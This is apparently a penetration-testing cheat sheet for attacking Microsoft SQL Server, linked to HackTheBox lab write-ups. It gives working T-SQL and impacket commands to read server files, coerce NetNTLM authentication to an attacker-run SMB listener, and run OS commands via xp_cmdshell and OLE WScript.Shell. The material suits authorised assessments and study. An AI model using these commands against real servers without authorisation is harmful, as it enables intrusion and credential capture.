---
title: "MSSQL Cheat Sheet: File Access, NTLM and Command Execution"
description: "SQL Server enumeration, directory and file access, NTLM authentication, xp_cmdshell and OLE execution."
icon: microsoft
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---
# MSSQL

<p><i class="fa-microsoft" style="color:red;">:microsoft:</i> <strong>1433/TCP</strong></p>

**Port details:** 1433/TCP default instance; 1434/UDP SQL Browser; named instances can use other TCP ports

## Quick start

{% code title="Connect using SQL authentication or Windows authentication; password is prompted" overflow="wrap" %}
```bash
TARGET=192.0.2.10
PORT=1433
DOMAIN=lab.example
USER=analyst

impacket-mssqlclient "$USER@$TARGET" -port "$PORT"
# Alternative for a domain account:
impacket-mssqlclient "$DOMAIN/$USER@$TARGET" -windows-auth -port "$PORT"
```
{% endcode %}

Run only the authentication form that matches the account. SQL logins and Windows identities are different namespaces.

<details open>

<summary>Identity, permissions and databases</summary>

Replace database, schema and table names with discovered values. Results depend on the current login and database permissions.

{% code title="T-SQL: establish the execution context" overflow="wrap" %}
```sql
SELECT @@VERSION AS version, SYSTEM_USER AS login_name, USER_NAME() AS database_user;
SELECT IS_SRVROLEMEMBER('sysadmin') AS is_sysadmin;
SELECT name FROM sys.databases;
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
```
{% endcode %}

{% code title="T-SQL: inspect the selected application database" overflow="wrap" %}
```sql
USE [appdb];
SELECT TABLE_SCHEMA, TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_TYPE = 'BASE TABLE';
SELECT COLUMN_NAME, DATA_TYPE FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_SCHEMA = 'dbo' AND TABLE_NAME = 'users';
SELECT TOP (10) * FROM dbo.users;
```
{% endcode %}

</details>

<details open>

<summary>Directory listing and file reads</summary>

`xp_dirtree` lists names only. `OPENROWSET(BULK)` reads contents when bulk permissions and OS file access allow it. Paths are on the SQL server; cloud editions differ. Manager located a web-downloadable backup through the directory listing.

{% code title="T-SQL: list server-side files when execution on xp_dirtree is allowed" overflow="wrap" %}
```sql
EXEC master.sys.xp_dirtree N'C:\inetpub\wwwroot', 1, 1;
```
{% endcode %}

{% code title="T-SQL: read a server-side text file with bulk permissions" overflow="wrap" %}
```sql
SELECT BulkColumn FROM OPENROWSET(BULK N'C:\Windows\win.ini', SINGLE_CLOB) AS file_data;
```
{% endcode %}

</details>

<details open>

<summary>Outbound SMB authentication</summary>

Use the reachable assessment listener address instead of `192.0.2.20`. Permitted outbound SMB may expose a NetNTLM challenge-response. It is not an NT hash for Pass-the-Hash; cracking and relay need their own prerequisites.

{% code title="Bash: start a dedicated SMB listener on the assessment host" overflow="wrap" %}
```bash
mkdir -p capture
sudo impacket-smbserver AUDIT ./capture -smb2support
```
{% endcode %}

{% code title="T-SQL: request a UNC path on the assessment host" overflow="wrap" %}
```sql
EXEC master.sys.xp_dirtree N'\\192.0.2.20\AUDIT', 1, 1;
```
{% endcode %}

</details>

<details open>

<summary>Command execution: xp_cmdshell</summary>

Enabling needs configuration rights; execution needs its own permission. Sysadmins normally use the SQL service identity; delegated users may use a proxy. Record settings first. Afterward restore the original xp_cmdshell and advanced-options values; if originally disabled, use `EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;`.

{% code title="T-SQL: record the original settings before any change" overflow="wrap" %}
```sql
SELECT name, value_in_use FROM sys.configurations WHERE name IN ('show advanced options', 'xp_cmdshell', 'Ole Automation Procedures');
```
{% endcode %}

{% code title="T-SQL: enable if permitted and confirm execution" overflow="wrap" %}
```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC master.sys.xp_cmdshell 'whoami';
```
{% endcode %}

{% code title="Impacket console alternative; these are client commands, not T-SQL" overflow="wrap" %}
```text
enable_xp_cmdshell
xp_cmdshell whoami
```
{% endcode %}

</details>

<details open>

<summary>Alternative execution: OLE Automation on Windows</summary>

Windows OLE execution needs an available COM object, OLE Automation enabled and procedure-execution rights. The service account must write the output path. Read the file with an available file-read method; status codes alone do not show stdout. Remove `sql-audit.txt` and restore both configuration settings afterward.

{% code title="T-SQL: execute a command using WScript.Shell" overflow="wrap" %}
```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'Ole Automation Procedures', 1;
RECONFIGURE;
DECLARE @shell int, @hr int, @exit int;
EXEC @hr = sp_OACreate 'WScript.Shell', @shell OUTPUT;
IF @hr <> 0 THROW 50000, 'COM object creation failed', 1;
EXEC @hr = sp_OAMethod @shell, 'Run', @exit OUTPUT,
    'cmd.exe /c whoami > C:\Windows\Temp\sql-audit.txt', 0, 1;
SELECT @hr AS com_status, @exit AS process_exit_code;
EXEC sp_OADestroy @shell;
```
{% endcode %}

</details>

<details open>

<summary>Impersonation and linked-server context</summary>

Impersonate only an allowed login and finish with REVERT. Linked-server access depends on login mapping, data access and RPC configuration; finding a link does not grant remote sysadmin.

{% code title="Impacket console: inspect available trust paths" overflow="wrap" %}
```text
enum_impersonate
enum_links
```
{% endcode %}

{% code title="T-SQL: use an allowed impersonation, verify it, and return" overflow="wrap" %}
```sql
EXECUTE AS LOGIN = 'delegated_login';
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
REVERT;
```
{% endcode %}

</details>

## Troubleshooting

| Symptom | Check next |
| --- | --- |
| Login works but xp_cmdshell fails | Inspect execution/configuration rights; continue with directory, data or file operations that the login actually permits. |
| OPENROWSET cannot read the file | Check bulk permission, server-side path, file identity and OS ACLs; xp_dirtree only lists names. |
| UNC request produces no capture | Check outbound TCP/445, service identity, listener reachability and NTLM policy. |
| Commands appear to do nothing in another client | Separate Impacket console helpers from T-SQL; submit DECLARE and its uses in the same batch. |

## References and next steps

- [Microsoft xp_cmdshell behavior and permissions](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql)
- [Microsoft OPENROWSET BULK](https://learn.microsoft.com/en-us/sql/t-sql/functions/openrowset-bulk-transact-sql?view=sql-server-ver17)
- [Microsoft OLE object creation](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/sp-oacreate-transact-sql)
- [Microsoft OLE Automation configuration](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/ole-automation-procedures-server-configuration-option)
- [Impacket SQL console implementation](https://github.com/fortra/impacket/blob/master/impacket/examples/mssqlshell.py)
- [xp_cmdshell: EscapeTwo](../hackthebox/windows-easy/escapetwo-hackthebox-writeup.md)
- [Directory listing: Manager](../hackthebox/windows-medium/manager.md)
- [Outbound authentication: Escape](../hackthebox/windows-medium/escape-hackthebox-writeup-mssql-coercion-and-ad-cs-esc1.md)
- [Connection payloads](../cheat-sheets/reverse-shells.md)
- [File transfer methods](../cheat-sheets/post-exploitation.md)
